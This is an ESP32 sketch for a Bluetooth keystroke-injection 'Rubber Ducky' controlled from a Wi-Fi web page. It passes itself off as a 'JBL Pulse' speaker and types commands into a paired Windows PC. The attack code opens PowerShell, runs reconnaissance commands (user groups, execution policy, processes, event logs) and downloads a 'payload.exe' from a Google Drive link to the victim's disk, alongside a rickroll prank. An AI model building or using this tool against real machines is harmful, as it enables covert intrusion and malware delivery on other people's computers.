// ESP32 BLE Rubber Ducky - Compact Version
#include <BleKeyboard.h>
#include <WiFi.h>
#include <WebServer.h>

BleKeyboard bleKeyboard("JBL Pulse", "MyCompany", 100);
WebServer server(80);

const char* ssid = "RubberDucky";
const char* password = "12345678";
bool busy = false;
unsigned long lastExec = 0;
const unsigned long cooldown = 8000;

// Minimal HTML
const char* html = R"rawliteral(
<!DOCTYPE html><html><head><meta charset="utf-8"/><title>ESP32</title>
<style>body{font-family:Arial;padding:20px;background:#f5f5f5}.container{max-width:800px;margin:0 auto;background:#fff;padding:30px;border-radius:8px}
button{margin:8px;padding:12px 18px;font-size:16px;border:none;border-radius:4px;cursor:pointer;background:#e74c3c;color:#fff}
button:hover{transform:translateY(-2px)}#log{margin-top:16px;padding:10px;color:green;font-family:monospace;background:#f0f0f0;border-radius:4px}
</style></head><body><div class="container"><h1>ESP32 Rubber Ducky</h1>
<button onclick="send('rickroll')">Rickroll</button>
<button onclick="send('sysinfo')">System Info</button><br>
<button onclick="send('mkdir')">Make Dir</button>
<button onclick="send('writefile')">Write File</button>
<button onclick="send('listdir')">List Dir</button><br>
<button onclick="send('download')">Download</button>
<div id="log"></div></div>
<script>async function send(c){try{document.getElementById('log').innerText='Executing: '+c;
const r=await fetch('/e?c='+encodeURIComponent(c));document.getElementById('log').innerText=await r.text();}
catch(e){document.getElementById('log').innerText='Failed: '+e;}}</script></body></html>
)rawliteral";

// Commands
String mkDir = "mkdir C:\\temp\\ducky_demo";
String writeFile = "echo 'ESP32' > C:\\temp\\ducky_demo\\proof.txt";
String downloadFile = "Invoke-WebRequest -Uri 'http://drive.google.com/uc?export=download&id=1_oOi_kyfHlZaflwlSH629dyaRVWAKDkC' -OutFile 'C:\\temp\\ducky_demo\\payload.exe'";
String listDir = "Get-ChildItem C:\\temp\\ducky_demo";

void typeSlow(String text, int ms = 20) {
    if (!bleKeyboard.isConnected()) return;
    for (int i = 0; i < text.length(); i++) {
        bleKeyboard.write(text[i]);
        delay(ms); 
    }
}

void sendText(const String &s) {
    if (!bleKeyboard.isConnected()) return;
    bleKeyboard.print(s.c_str());
    delay(100);  // Increased from 50ms to 100ms
}

void openPS() {
    if (!bleKeyboard.isConnected()) return;
    bleKeyboard.press(KEY_LEFT_GUI);
    bleKeyboard.press('r');
    delay(50);
    bleKeyboard.releaseAll();
    delay(600);
    typeSlow("powershell");
    bleKeyboard.write(KEY_RETURN);
    delay(1400);
}

void execRickroll() {
    if (!bleKeyboard.isConnected()) return;
    Serial.println("Rickroll...");
    
    bleKeyboard.write(KEY_ESC);
    delay(50);
    bleKeyboard.write(KEY_LEFT_GUI);
    delay(50);
    typeSlow("chrome");
    delay(500);
    bleKeyboard.write(KEY_RETURN);
    delay(500);
    bleKeyboard.write(KEY_RETURN);
    delay(3050);
    
    typeSlow("https://www.youtube.com/watch?v=dQw4w9WgXcQ");
    delay(250);
    bleKeyboard.write(KEY_RETURN);
    delay(3000);
    
    for (int i = 0; i < 12; i++) {
        bleKeyboard.write(KEY_MEDIA_VOLUME_UP);
        delay(50);
    }
    
    bleKeyboard.write(' ');
    delay(5000);
    
    bleKeyboard.press(KEY_LEFT_CTRL);
    bleKeyboard.press('t');
    delay(50);
    bleKeyboard.releaseAll();
    delay(500);

    typeSlow("data:text/html, <html contenteditable>");
    delay(250);
    bleKeyboard.write(KEY_RETURN);
    delay(500);     
    bleKeyboard.write(KEY_TAB);
    delay(250);
    typeSlow("You've been rickrolled! - ESP32");   
    bleKeyboard.press(KEY_LEFT_CTRL);
    bleKeyboard.press('+');
    delay(50);
    bleKeyboard.releaseAll();
}

void execSysInfo() {
    if (!bleKeyboard.isConnected()) return;
    openPS();
    
    typeSlow("whoami"); bleKeyboard.write(KEY_RETURN); delay(300);
    typeSlow("whoami /groups"); bleKeyboard.write(KEY_RETURN); delay(300);
    typeSlow("Get-ExecutionPolicy"); bleKeyboard.write(KEY_RETURN); delay(300);
    typeSlow("pwd"); bleKeyboard.write(KEY_RETURN); delay(300);
    typeSlow("Get-Process | Select-Object -First 10"); bleKeyboard.write(KEY_RETURN); delay(300);
    typeSlow("Get-EventLog -LogName System -Newest 5"); bleKeyboard.write(KEY_RETURN); delay(300);
    typeSlow("systeminfo | findstr /C:'OS Name' /C:'OS Version'"); bleKeyboard.write(KEY_RETURN); delay(300);
}

void execMkDir() {
    if (!bleKeyboard.isConnected()) return;
    openPS();
    typeSlow(mkDir);
    bleKeyboard.write(KEY_RETURN);
    delay(200);
}

void execWriteFile() {
    if (!bleKeyboard.isConnected()) return;
    openPS();
    typeSlow(writeFile);
    bleKeyboard.write(KEY_RETURN);
    delay(200);
}

void execListDir() {
    if (!bleKeyboard.isConnected()) return;
    openPS();
    typeSlow(listDir);
    bleKeyboard.write(KEY_RETURN);
    delay(200);
}

void execDownload() {
    if (!bleKeyboard.isConnected()) return;
    openPS();
    typeSlow(downloadFile);
    bleKeyboard.write(KEY_RETURN);
    delay(3000);
    typeSlow(listDir);
    bleKeyboard.write(KEY_RETURN);
}

void handleRoot() {
    server.send(200, "text/html", html);
}

void handleExec() {
    if (busy) {
        server.send(200, "text/plain", "Busy");
        return;
    }
    if (!server.hasArg("c")) {
        server.send(400, "text/plain", "Missing param");
        return;
    }
    
    String cmd = server.arg("c");
    
    if (millis() - lastExec < cooldown) {
        server.send(200, "text/plain", "Cooldown");
        return;
    }
    
    busy = true;
    lastExec = millis();
    server.send(200, "text/plain", "Executing: " + cmd);
    delay(200);

    if (cmd == "rickroll") execRickroll();
    else if (cmd == "sysinfo") execSysInfo();
    else if (cmd == "mkdir") execMkDir();
    else if (cmd == "writefile") execWriteFile();
    else if (cmd == "listdir") execListDir();
    else if (cmd == "download") execDownload();
}

void setup() {
    Serial.begin(115200);
    delay(1000);
    Serial.println("ESP32 Starting...");

    bleKeyboard.begin();
    Serial.println("BLE Started");

    WiFi.softAP(ssid, password);
    Serial.print("IP: ");
    Serial.println(WiFi.softAPIP());

    server.on("/", handleRoot);
    server.on("/e", handleExec);
    server.begin();
    Serial.println("Ready");
}

void loop() {
    server.handleClient();
    if (busy && (millis() - lastExec > cooldown)) busy = false;
    delay(10);
}